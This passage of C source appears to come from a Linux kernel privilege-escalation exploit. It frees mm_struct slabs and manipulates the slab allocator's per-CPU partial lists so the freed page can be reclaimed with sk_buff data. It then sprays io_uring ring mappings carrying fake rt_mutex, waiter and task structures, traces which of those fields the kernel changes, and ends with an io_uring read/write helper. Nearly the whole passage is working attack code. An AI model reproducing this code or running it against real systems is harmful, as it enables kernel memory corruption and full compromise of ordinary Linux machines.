    return 0;
  }

  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);
  pr_info("mm leaked=%016zx base=%016zx object_index=%zu\n",
          leaked, base, (leaked - base) / MM_STRUCT_SZ);
  if (!prepare_skb_payload(base, payload_mode)) {
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv));
  int sndbuf = 8 << 20;
  setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
  if (reclaim_flags >= 0) {
    fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
  }
  int pcp_shaping_sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv));

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

  pin_to_core(CORE);
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();

  struct mm_slabinfo slab_before = {0};
  if (!read_mm_slabinfo(&slab_before)) {
    pr_warning("mm slab gate: cannot read /proc/slabinfo\n");
    close(pcp_shaping_sv[0]);
    close(pcp_shaping_sv[1]);
    close_reclaim_sockets();
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++)
      kill_child(prepare_ctx.childs[i]);
    cleanup_page_prepare_state();
    return 0;
  }

  /* Force a known CPU-partial state before freeing the target. mm_struct
   * has cpu_partial=13 and min_partial=5 on this kernel. One first-free
   * from each full prepare slab contributes one partial object; 16 flush
   * slabs guarantee an overflow/reset before the target page is touched. */
  size_t prepare_slabs = prepare_ctx.mm_cnt / mm_objs_per_slab;
  size_t flush_slabs = 16;
  if (flush_slabs > prepare_slabs)
    flush_slabs = prepare_slabs;
  for (size_t i = 0; i < flush_slabs; i++) {
    size_t index = i * mm_objs_per_slab;
    kill_child(prepare_ctx.childs[index]);
    prepare_ctx.childs[index] = -1;
  }
  for (size_t i = 0; i < flush_slabs; i++) {
    size_t index = i * mm_objs_per_slab;
    SYSCHK(close(prepare_ctx.memfds[index]));
    prepare_ctx.memfds[index] = -1;
  }

  /* The pre/leak/post burst spans exactly two full 34-object slabs. Their
   * children are already dead, while these mem fds hold the mm_count refs.
   * Closing every ref now empties both slabs while the target is frozen on
   * this CPU's private partial list. */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    SYSCHK(close(pre_ctx.memfds[i]));
    pre_ctx.memfds[i] = -1;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    SYSCHK(close(post_ctx.memfds[i]));
    post_ctx.memfds[i] = -1;
  }

  SYSCHK(close(pcp_shaping_sv[0]));
  SYSCHK(close(pcp_shaping_sv[1]));
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  SYSCHK(close(memfd_leak));
  memfd_leak = -1;

  int reclaim_sends = SKB_RECLAIM_SENDS;
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  reclaim_sends = APP_SLIDE_RECLAIM_SENDS;
#endif
  int reclaim_sent = 0;

  /* The remaining full prepare slabs overflow cpu_partial again. The
   * unfreeze pass discards the now-empty target to the order-3 PCP; put an
   * order-3 skb allocation directly after every trigger so the exposure
   * window is one syscall rather than the whole drain loop. */
  size_t drain_triggers = prepare_slabs - flush_slabs;
  for (size_t i = 0; i < drain_triggers; i++) {
    size_t index = (flush_slabs + i) * mm_objs_per_slab;
    kill_child(prepare_ctx.childs[index]);
    prepare_ctx.childs[index] = -1;
    SYSCHK(close(prepare_ctx.memfds[index]));
    prepare_ctx.memfds[index] = -1;

    if (reclaim_sent < reclaim_sends) {
      errno = 0;
      if (sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT) > 0)
        reclaim_sent++;
    }
  }

  while (reclaim_sent < reclaim_sends) {
    errno = 0;
    if (sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT) <= 0)
      break;
    reclaim_sent++;
  }
  pr_info("mm cpu-partial flush=%zu drain=%zu\n",
          flush_slabs, drain_triggers);
  pr_info("sk_buff reclaim sends=%d/%d mode=%d\n",
          reclaim_sent, reclaim_sends, payload_mode);

  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  pr_info("mm slab gate before=%lu/%lu after=%lu/%lu\n",
          slab_before.active_slabs, slab_before.num_slabs,
          slab_after.active_slabs, slab_after.num_slabs);
  if (!slab_after_ok || slab_after.num_slabs >= slab_before.num_slabs) {
    pr_warning("mm slab gate rejected reclaim: target slab was not discarded\n");
    close_reclaim_sockets();
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      if (prepare_ctx.childs[i] > 0) {
        kill_child(prepare_ctx.childs[i]);
        prepare_ctx.childs[i] = -1;
      }
    }
    cleanup_page_prepare_state();
    return 0;
  }

  kernelsnitch_cleanup(ks);
  ks = NULL;

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) {
      SYSCHK(close(prepare_ctx.memfds[i]));
      prepare_ctx.memfds[i] = -1;
    }
    if (prepare_ctx.childs[i] > 0) {
      kill_child(prepare_ctx.childs[i]);
      prepare_ctx.childs[i] = -1;
    }
  }

  return base;
}

uintptr_t prepare_good_kernel_page(int payload_mode) {
  int max_attempts = KERNEL_PAGE_SETUP_ATTEMPTS;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    max_attempts = SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS;
  } else if (payload_mode == PAGE_PAYLOAD_FOPS || payload_mode == PAGE_PAYLOAD_MISC_READ || payload_mode == PAGE_PAYLOAD_MISC_WRITE) {
    max_attempts = FOPS_KERNEL_PAGE_SETUP_ATTEMPTS;
  }
  if (getenv("CONTROLLED_RECLAIM"))
    max_attempts = 1;
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    size_t started_ns = gettime_ns();
    uintptr_t base = prepare_kernel_page(payload_mode);
    size_t elapsed_ms = (gettime_ns() - started_ns) / 1000000ULL;
    pr_info("kernel page prepare mode=%d attempt=%d/%d elapsed_ms=%zu "
            "base=%016zx\n",
            payload_mode, attempt, max_attempts, elapsed_ms, base);
    if (base) {
      return base;
    }
    pr_warning("prepare_kernel_page retry %d/%d\n", attempt,
               max_attempts);
  }
  pr_warning("prepare_kernel_page did not find usable nonzero source pointers\n");
  return 0;
}

#ifndef __NR_io_uring_setup
#define __NR_io_uring_setup 425
#endif
#ifndef __NR_io_uring_enter
#define __NR_io_uring_enter 426
#endif

struct uring_sqe {
  uint8_t opcode;
  uint8_t flags;
  uint16_t ioprio;
  int32_t fd;
  uint64_t off;
  uint64_t addr;
  uint32_t len;
  uint32_t rw_flags;
  uint64_t user_data;
  uint16_t buf_index;
  uint16_t personality;
  int32_t splice_fd_in;
  uint64_t pad2[2];
};

struct uring_cqe {
  uint64_t user_data;
  int32_t res;
  uint32_t flags;
};

struct uring_params {
  uint32_t sq_entries;
  uint32_t cq_entries;
  uint32_t flags;
  uint32_t sq_thread_cpu;
  uint32_t sq_thread_idle;
  uint32_t features;
  uint32_t wq_fd;
  uint32_t resv[3];
  struct {
    uint32_t head, tail, ring_mask, ring_entries, flags, dropped, array, resv1, resv2;
  } sq_off;
  struct {
    uint32_t head, tail, ring_mask, ring_entries, overflow, cqes, flags, resv1, resv2;
  } cq_off;
};

#define URING_OFF_SQ_RING 0ULL
#define URING_OFF_CQ_RING 0x8000000ULL
#define URING_OFF_SQES    0x10000000ULL
#define IORING_OP_READV   1
#define IORING_OP_WRITEV  2
#define IORING_ENTER_GETEVENTS 1

#define CONTROLLED_URING_PREWARM 8
#define CONTROLLED_URING_MAX 16

struct controlled_uring_hold {
  int fd;
  void *rings;
  size_t rings_size;
  void *sqes;
  size_t sqes_size;
};

static int controlled_uring_prewarm_fds[CONTROLLED_URING_PREWARM];
static int controlled_uring_prewarm_count;
static struct controlled_uring_hold
    controlled_uring_holds[CONTROLLED_URING_MAX];
static int controlled_uring_hold_count;

#if defined(RMG_DIAG_URING_FIELD_TRACE) && RMG_DIAG_URING_FIELD_TRACE
#define CONTROLLED_URING_TRACE_MAX_CHUNKS 512
#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
#define CONTROLLED_URING_TRACE_VALUE_COUNT 15
#endif
static uint16_t controlled_uring_ring_baseline
    [CONTROLLED_URING_MAX][CONTROLLED_URING_TRACE_MAX_CHUNKS];
static uint16_t controlled_uring_sqes_baseline
    [CONTROLLED_URING_MAX][CONTROLLED_URING_TRACE_MAX_CHUNKS];
static int controlled_uring_trace_baseline_valid;
static int controlled_uring_ring_field_delta_seen;

int controlled_uring_field_trace_has_ring_delta(void) {
  return controlled_uring_ring_field_delta_seen;
}

static uint64_t controlled_uring_trace_u64(const unsigned char *chunk,
                                            size_t off) {
  uint64_t value = 0;
  memcpy(&value, chunk + off, sizeof(value));
  return value;
}

static uint32_t controlled_uring_trace_u32(const unsigned char *chunk,
                                            size_t off) {
  uint32_t value = 0;
  memcpy(&value, chunk + off, sizeof(value));
  return value;
}

static uint16_t controlled_uring_trace_field_mask(
    const unsigned char *chunk
#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
    , uint64_t values[CONTROLLED_URING_TRACE_VALUE_COUNT]
#endif
    ) {
  const size_t payload_off = (size_t)(-SKB_DATA_DELTA);
  const size_t lock_off = (size_t)LOCK_OFF - payload_off;
  const size_t waiter_off = (size_t)W0_OFF - payload_off;
  const size_t task_off = (size_t)FAKE_TASK_OFF - payload_off;
  uint16_t mask = 0;

#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
  values[0] = controlled_uring_trace_u64(chunk, lock_off + 0x08);
  values[1] = controlled_uring_trace_u64(chunk, lock_off + 0x10);
  values[2] = controlled_uring_trace_u64(chunk, lock_off + 0x18);
  values[3] = controlled_uring_trace_u64(chunk, waiter_off + 0x00);
  values[4] = controlled_uring_trace_u64(chunk, waiter_off + 0x08);
  values[5] = controlled_uring_trace_u64(chunk, waiter_off + 0x10);
  values[6] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  values[7] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08);
  values[8] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10);
  values[9] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_TASK_OFF);
  values[10] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_LOCK_OFF);
  values[11] = controlled_uring_trace_u32(
      chunk, waiter_off + FAKE_WAITER_PRIO_OFF);
  values[12] = controlled_uring_trace_u64(
      chunk, waiter_off + FAKE_WAITER_DEADLINE_OFF);
  values[13] = controlled_uring_trace_u64(
      chunk, task_off + FAKE_TASK_PI_WAITERS_OFF);
  values[14] = controlled_uring_trace_u64(
      chunk, task_off + FAKE_TASK_PI_WAITERS_OFF + 0x08);

  if (values[0] != (uint64_t)fake_w0)
    mask |= 1u << 0;
  if (values[1] != (uint64_t)fake_w0)
    mask |= 1u << 1;
  if (values[2] != ((uint64_t)fake_task | 1ULL))
    mask |= 1u << 2;
  if (values[3] != 0)
    mask |= 1u << 3;
  if (values[4] != 0)
    mask |= 1u << 4;
  if (values[5] != 0)
    mask |= 1u << 5;
  if (values[6] != (uint64_t)fake_parent ||
      values[7] != (uint64_t)fake_right ||
      values[8] != (uint64_t)fake_left)
    mask |= 1u << 6;
  if (values[9] != (uint64_t)fake_task)
    mask |= 1u << 7;
  if (values[10] != (uint64_t)fake_lock)
    mask |= 1u << 8;
  if (values[11] != FAKE_WAITER_PRIO)
    mask |= 1u << 9;
  if (values[12] != 0)
    mask |= 1u << 10;
  if (values[13] != 0 || values[14] != 0)
    mask |= 1u << 11;
#else
  /* Bits 0..11 identify only the selected rt_mutex/task fields. */
  if (controlled_uring_trace_u64(chunk, lock_off + 0x08) !=
      (uint64_t)fake_w0)
    mask |= 1u << 0;
  if (controlled_uring_trace_u64(chunk, lock_off + 0x10) !=
      (uint64_t)fake_w0)
    mask |= 1u << 1;
  if (controlled_uring_trace_u64(chunk, lock_off + 0x18) !=
      ((uint64_t)fake_task | 1ULL))
    mask |= 1u << 2;
  if (controlled_uring_trace_u64(chunk, waiter_off + 0x00) != 0)
    mask |= 1u << 3;
  if (controlled_uring_trace_u64(chunk, waiter_off + 0x08) != 0)
    mask |= 1u << 4;
  if (controlled_uring_trace_u64(chunk, waiter_off + 0x10) != 0)
    mask |= 1u << 5;
  if (controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF) !=
          (uint64_t)fake_parent ||
      controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08) !=
          (uint64_t)fake_right ||
      controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10) !=
          (uint64_t)fake_left)
    mask |= 1u << 6;
  if (controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_TASK_OFF) != (uint64_t)fake_task)
    mask |= 1u << 7;
  if (controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_LOCK_OFF) != (uint64_t)fake_lock)
    mask |= 1u << 8;
  if (controlled_uring_trace_u32(
          chunk, waiter_off + FAKE_WAITER_PRIO_OFF) != FAKE_WAITER_PRIO)
    mask |= 1u << 9;
  if (controlled_uring_trace_u64(
          chunk, waiter_off + FAKE_WAITER_DEADLINE_OFF) != 0)
    mask |= 1u << 10;
  if (controlled_uring_trace_u64(
          chunk, task_off + FAKE_TASK_PI_WAITERS_OFF) != 0 ||
      controlled_uring_trace_u64(
          chunk, task_off + FAKE_TASK_PI_WAITERS_OFF + 0x08) != 0)
    mask |= 1u << 11;
#endif
  return mask;
}

#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
static void controlled_uring_trace_log_delta_values(
    const char *stage, int hold_index, const char *region,
    size_t chunk_index,
    const uint64_t values[CONTROLLED_URING_TRACE_VALUE_COUNT],
    uint16_t baseline_mask, uint16_t delta) {
  const size_t payload_off = (size_t)(-SKB_DATA_DELTA);
  const size_t lock_off = (size_t)LOCK_OFF - payload_off;
  const size_t waiter_off = (size_t)W0_OFF - payload_off;
  const size_t task_off = (size_t)FAKE_TASK_OFF - payload_off;
  struct controlled_uring_trace_field {
    const char *name;
    size_t offset;
    uint64_t expected;
    unsigned int width;
    unsigned int bit;
  };
  const struct controlled_uring_trace_field fields[] = {
      {"lock+0x08", lock_off + 0x08, (uint64_t)fake_w0, 8, 0},
      {"lock+0x10", lock_off + 0x10, (uint64_t)fake_w0, 8, 1},
      {"lock+0x18", lock_off + 0x18,
       ((uint64_t)fake_task | 1ULL), 8, 2},
      {"waiter+0x00", waiter_off + 0x00, 0, 8, 3},
      {"waiter+0x08", waiter_off + 0x08, 0, 8, 4},
      {"waiter+0x10", waiter_off + 0x10, 0, 8, 5},
      {"waiter.pi_tree+0x00",
       waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF,
       (uint64_t)fake_parent, 8, 6},
      {"waiter.pi_tree+0x08",
       waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08,
       (uint64_t)fake_right, 8, 6},
      {"waiter.pi_tree+0x10",
       waiter_off + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10,
       (uint64_t)fake_left, 8, 6},
      {"waiter.task", waiter_off + FAKE_WAITER_TASK_OFF,
       (uint64_t)fake_task, 8, 7},
      {"waiter.lock", waiter_off + FAKE_WAITER_LOCK_OFF,
       (uint64_t)fake_lock, 8, 8},
      {"waiter.prio", waiter_off + FAKE_WAITER_PRIO_OFF,
       FAKE_WAITER_PRIO, 4, 9},
      {"waiter.deadline", waiter_off + FAKE_WAITER_DEADLINE_OFF,
       0, 8, 10},
      {"task.pi_waiters+0x00",
       task_off + FAKE_TASK_PI_WAITERS_OFF, 0, 8, 11},
      {"task.pi_waiters+0x08",
       task_off + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0, 8, 11},
  };

  for (size_t i = 0; i < sizeof(fields) / sizeof(fields[0]); i++) {
    const struct controlled_uring_trace_field *field = &fields[i];
    const uint16_t bit = (uint16_t)(1u << field->bit);
    if (!(delta & bit))
      continue;

    const uint64_t observed = values[i];
    const size_t mapping_offset =
        chunk_index * ORDER3_SIZE + field->offset;
    /* A clear baseline bit proves this field group matched these values. */
    if (baseline_mask & bit) {
      pr_info("uring field value stage=%s hold=%d region=%s chunk=%zu "
              "map_off=0x%zx field=%s field_off=0x%zx width=%u "
              "before=not-captured expected=0x%016llx after=0x%016llx "
              "baseline_mask=%04x\n",
              stage, hold_index, region, chunk_index, mapping_offset,
              field->name, field->offset, field->width,
              (unsigned long long)field->expected,
              (unsigned long long)observed, baseline_mask);
    } else {
      pr_info("uring field value stage=%s hold=%d region=%s chunk=%zu "
              "map_off=0x%zx field=%s field_off=0x%zx width=%u "
              "before=0x%016llx expected=0x%016llx after=0x%016llx\n",
              stage, hold_index, region, chunk_index, mapping_offset,
              field->name, field->offset, field->width,
              (unsigned long long)field->expected,
              (unsigned long long)field->expected,
              (unsigned long long)observed);
    }
  }
}
#endif

static void controlled_uring_trace_region(
    const char *stage, int hold_index, int region_index,
    const unsigned char *mapping, size_t mapping_size, int save_baseline,
    uint16_t baseline[CONTROLLED_URING_MAX]
        [CONTROLLED_URING_TRACE_MAX_CHUNKS]) {
  const char *region = region_index == 0 ? "rings" : "sqes";
  size_t chunks = mapping_size / ORDER3_SIZE;
  size_t changed_chunks = 0;
  uint16_t field_delta_mask = 0;
  uint16_t seed_field_mask = 0;
  if (!mapping || chunks > CONTROLLED_URING_TRACE_MAX_CHUNKS) {
    pr_warning("uring field trace stage=%s hold=%d region=%s skipped bytes=%zu chunks=%zu\n",
               stage, hold_index, region, mapping_size, chunks);
    rmg_diag_checkpoint_text("uring-field-scan-skip", hold_index,
                             region_index, region);
    return;
  }

  for (size_t i = 0; i < chunks; i++) {
#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
    uint64_t observed_values[CONTROLLED_URING_TRACE_VALUE_COUNT];
    uint16_t observed = controlled_uring_trace_field_mask(
        mapping + i * ORDER3_SIZE, observed_values);
#else
    uint16_t observed = controlled_uring_trace_field_mask(
        mapping + i * ORDER3_SIZE);
#endif
    if (save_baseline) {
      baseline[hold_index][i] = observed;
      seed_field_mask |= observed;
      continue;
    }
    uint16_t delta = observed ^ baseline[hold_index][i];
    if (delta) {
      if (region_index == 0)
        controlled_uring_ring_field_delta_seen = 1;
      changed_chunks++;
      field_delta_mask |= delta;
      if (changed_chunks <= 4)
        pr_info("uring field delta stage=%s hold=%d region=%s chunk=%zu baseline=%04x observed=%04x delta=%04x\n",
                stage, hold_index, region, i,
                baseline[hold_index][i], observed, delta);
#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE
      if (changed_chunks <= 4)
        controlled_uring_trace_log_delta_values(
            stage, hold_index, region, i, observed_values,
            baseline[hold_index][i], delta);
#endif
    }
  }

  pr_info("uring field scan stage=%s hold=%d region=%s bytes=%zu chunks=%zu baseline=%d seed_fields=%04x changed_chunks=%zu changed_fields=%04x\n",
          stage, hold_index, region, mapping_size, chunks, save_baseline,
          seed_field_mask, changed_chunks, field_delta_mask);
  char summary[160];
  snprintf(summary, sizeof(summary),
           "region=%s bytes=%zu chunks=%zu baseline=%d seed_fields=%04x changed_chunks=%zu changed_fields=%04x",
           region, mapping_size, chunks, save_baseline, seed_field_mask,
           changed_chunks, field_delta_mask);
  rmg_diag_checkpoint_text("uring-field-scan", hold_index, region_index,
                           summary);
}

void controlled_uring_field_trace(const char *stage, int save_baseline) {
  if (!save_baseline && !controlled_uring_trace_baseline_valid) {
    pr_warning("uring field trace stage=%s has no baseline\n", stage);
    rmg_diag_checkpoint("uring-field-scan-no-baseline", 0, 0);
    return;
  }
  if (save_baseline)
    controlled_uring_ring_field_delta_seen = 0;
  for (int i = 0; i < controlled_uring_hold_count; i++) {
    struct controlled_uring_hold *hold = &controlled_uring_holds[i];
    controlled_uring_trace_region(
        stage, i, 0, hold->rings, hold->rings_size, save_baseline,
        controlled_uring_ring_baseline);
    controlled_uring_trace_region(
        stage, i, 1, hold->sqes, hold->sqes_size, save_baseline,
        controlled_uring_sqes_baseline);
  }
  if (save_baseline)
    controlled_uring_trace_baseline_valid = 1;
  rmg_diag_checkpoint("uring-field-scan-done", controlled_uring_hold_count,
                      save_baseline);
}
#endif

static size_t controlled_uring_alloc_size(size_t used) {
  size_t pages = (used + PAGE_SIZE - 1) / PAGE_SIZE;
  size_t rounded = 1;
  while (rounded < pages)
    rounded <<= 1;
  return rounded * PAGE_SIZE;
}

static int controlled_uring_prewarm(void) {
  if (controlled_uring_prewarm_count)
    return controlled_uring_prewarm_count;

  struct rlimit memlock;
  if (getrlimit(RLIMIT_MEMLOCK, &memlock) == 0) {
    rlim_t old_cur = memlock.rlim_cur;
    if (memlock.rlim_cur < memlock.rlim_max) {
      memlock.rlim_cur = memlock.rlim_max;
      setrlimit(RLIMIT_MEMLOCK, &memlock);
      getrlimit(RLIMIT_MEMLOCK, &memlock);
    }
    pr_info("controlled memlock soft=%llu->%llu hard=%llu\n",
            (unsigned long long)old_cur,
            (unsigned long long)memlock.rlim_cur,
            (unsigned long long)memlock.rlim_max);
  }

  for (int i = 0; i < CONTROLLED_URING_PREWARM; i++) {
    struct uring_params p;
    memset(&p, 0, sizeof(p));
    int fd = (int)syscall(__NR_io_uring_setup, 1, &p);
    if (fd < 0) {
      pr_warning("controlled io_uring prewarm setup=%d errno=%d\n", i,
                 errno);
      break;
    }
    controlled_uring_prewarm_fds[controlled_uring_prewarm_count++] = fd;
  }
  return controlled_uring_prewarm_count;
}

static void controlled_uring_finish_prewarm(void) {
  for (int i = 0; i < controlled_uring_prewarm_count; i++) {
    close(controlled_uring_prewarm_fds[i]);
    controlled_uring_prewarm_fds[i] = -1;
  }
  controlled_uring_prewarm_count = 0;
}

static int controlled_uring_spray_one(unsigned entries) {
  if (controlled_uring_hold_count >= CONTROLLED_URING_MAX)
    return 0;

  struct uring_params p;
  memset(&p, 0, sizeof(p));
  int fd = (int)syscall(__NR_io_uring_setup, entries, &p);
  if (fd < 0) {
    pr_warning("controlled spectrum setup entries=%u errno=%d\n",
               entries, errno);
    return 0;
  }

  size_t sq_ring_used = p.sq_off.array +
                        (size_t)p.sq_entries * sizeof(uint32_t);
  size_t cq_ring_used = p.cq_off.cqes +
                        (size_t)p.cq_entries * sizeof(struct uring_cqe);
  size_t rings_used = sq_ring_used > cq_ring_used ?
                      sq_ring_used : cq_ring_used;
  size_t sqes_used = (size_t)p.sq_entries * sizeof(struct uring_sqe);
  size_t rings_size = controlled_uring_alloc_size(rings_used);
  size_t sqes_size = controlled_uring_alloc_size(sqes_used);

  void *rings = mmap(NULL, rings_size, PROT_READ | PROT_WRITE,
                     MAP_SHARED | MAP_POPULATE, fd, URING_OFF_SQ_RING);
  void *sqes = mmap(NULL, sqes_size, PROT_READ | PROT_WRITE,
                    MAP_SHARED | MAP_POPULATE, fd, URING_OFF_SQES);
  if (rings == MAP_FAILED || sqes == MAP_FAILED) {
    int saved = errno;
    if (rings != MAP_FAILED)
      munmap(rings, rings_size);
    if (sqes != MAP_FAILED)
      munmap(sqes, sqes_size);
    close(fd);
    errno = saved;
    pr_warning("controlled spectrum mmap entries=%u rings=%zu sqes=%zu errno=%d\n",
               entries, rings_size, sqes_size, errno);
    return 0;
  }

  size_t payload_off = (size_t)(-SKB_DATA_DELTA);
  if (payload_off + ORDER3_SIZE > SKB_SEND_SIZE) {
    munmap(rings, rings_size);
    munmap(sqes, sqes_size);
    close(fd);
    return 0;
  }
  const unsigned char *page_payload = skb_buf + payload_off;
  for (size_t off = 0; off + ORDER3_SIZE <= rings_size;
       off += ORDER3_SIZE)
    memcpy((unsigned char *)rings + off, page_payload, ORDER3_SIZE);
  for (size_t off = 0; off + ORDER3_SIZE <= sqes_size;
       off += ORDER3_SIZE)
    memcpy((unsigned char *)sqes + off, page_payload, ORDER3_SIZE);

  struct controlled_uring_hold *hold =
      &controlled_uring_holds[controlled_uring_hold_count++];
  hold->fd = fd;
  hold->rings = rings;
  hold->rings_size = rings_size;
  hold->sqes = sqes;
  hold->sqes_size = sqes_size;
  pr_info("controlled spectrum entries=%u ring_order=%zu sqe_order=%zu\n",
          entries, rings_size / PAGE_SIZE, sqes_size / PAGE_SIZE);
  return 1;
}

static int controlled_spectrum_reclaim(void) {
  static const unsigned entries[] = {
    512, 1024, 2048, 4096, 8192, 16384, 32768,
  };
  int sprayed = 0;
  for (size_t i = 0; i < sizeof(entries) / sizeof(entries[0]); i++) {
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("reclaim-spectrum-step-start", entries[i],
                        sprayed);
#endif
    sprayed += controlled_uring_spray_one(entries[i]);
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("reclaim-spectrum-step-done", entries[i],
                        sprayed);
#endif
  }
  pr_info("controlled spectrum total=%d\n", sprayed);
#if defined(RMG_DIAG_URING_FIELD_TRACE) && RMG_DIAG_URING_FIELD_TRACE
  controlled_uring_field_trace("before-pselect", 1);
#endif
  return sprayed;
}

static ssize_t uring_rw(int target_fd, int op, void *buf, size_t count, off_t offset) {
  struct uring_params p;
  memset(&p, 0, sizeof(p));

  int ring_fd = (int)syscall(__NR_io_uring_setup, 1, &p);
  if (ring_fd < 0) {
    pr_warning("uring setup failed errno=%d\n", errno);
    return -1;
  }

  size_t sq_sz = p.sq_off.array + p.sq_entries * sizeof(uint32_t);
  size_t cq_sz = p.cq_off.cqes + p.cq_entries * sizeof(struct uring_cqe);

  void *sq_ptr = mmap(NULL, sq_sz, PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE, ring_fd, URING_OFF_SQ_RING);
  void *cq_ptr = mmap(NULL, cq_sz, PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE, ring_fd, URING_OFF_CQ_RING);
  struct uring_sqe *sqes = mmap(NULL, p.sq_entries * sizeof(struct uring_sqe),
                                PROT_READ | PROT_WRITE,
                                MAP_SHARED | MAP_POPULATE, ring_fd, URING_OFF_SQES);

  if (sq_ptr == MAP_FAILED || cq_ptr == MAP_FAILED || sqes == MAP_FAILED) {
    pr_warning("uring mmap failed sq=%p cq=%p sqes=%p errno=%d\n",
               sq_ptr, cq_ptr, (void *)sqes, errno);
    close(ring_fd);
    return -1;
  }

  uint32_t *sq_tail = (uint32_t *)((char *)sq_ptr + p.sq_off.tail);
  uint32_t *sq_array = (uint32_t *)((char *)sq_ptr + p.sq_off.array);
  uint32_t *cq_head = (uint32_t *)((char *)cq_ptr + p.cq_off.head);
  uint32_t *cq_tail_p = (uint32_t *)((char *)cq_ptr + p.cq_off.tail);
  struct uring_cqe *cqes_p = (struct uring_cqe *)((char *)cq_ptr + p.cq_off.cqes);
  uint32_t mask = *(uint32_t *)((char *)sq_ptr + p.sq_off.ring_mask);
  uint32_t cq_mask = *(uint32_t *)((char *)cq_ptr + p.cq_off.ring_mask);

  struct iovec iov;
  iov.iov_base = buf;
  iov.iov_len = count;

  uint32_t tail = *sq_tail;
  uint32_t idx = tail & mask;
  memset(&sqes[idx], 0, sizeof(sqes[idx]));
  sqes[idx].opcode = op;
  sqes[idx].fd = target_fd;
  sqes[idx].addr = (uint64_t)(uintptr_t)&iov;
  sqes[idx].len = 1;
  sqes[idx].off = (uint64_t)offset;
  sqes[idx].user_data = 0x4343;
  sq_array[idx] = idx;
  __atomic_store_n(sq_tail, tail + 1, __ATOMIC_RELEASE);

  long ret = syscall(__NR_io_uring_enter, ring_fd, 1, 1, IORING_ENTER_GETEVENTS, NULL, 0);

  ssize_t result = -1;
  if (ret < 0) {
    pr_warning("uring enter failed errno=%d\n", errno);
  } else {
    uint32_t ch = __atomic_load_n(cq_head, __ATOMIC_ACQUIRE);
    uint32_t ct = __atomic_load_n(cq_tail_p, __ATOMIC_ACQUIRE);
    if (ct != ch) {
      struct uring_cqe *cqe = &cqes_p[ch & cq_mask];
      result = cqe->res;
      pr_info("uring cqe op=%d fd=%d res=%d\n", op, target_fd, cqe->res);
      __atomic_store_n(cq_head, ch + 1, __ATOMIC_RELEASE);
    } else {
      pr_warning("uring no cqe\n");
    }
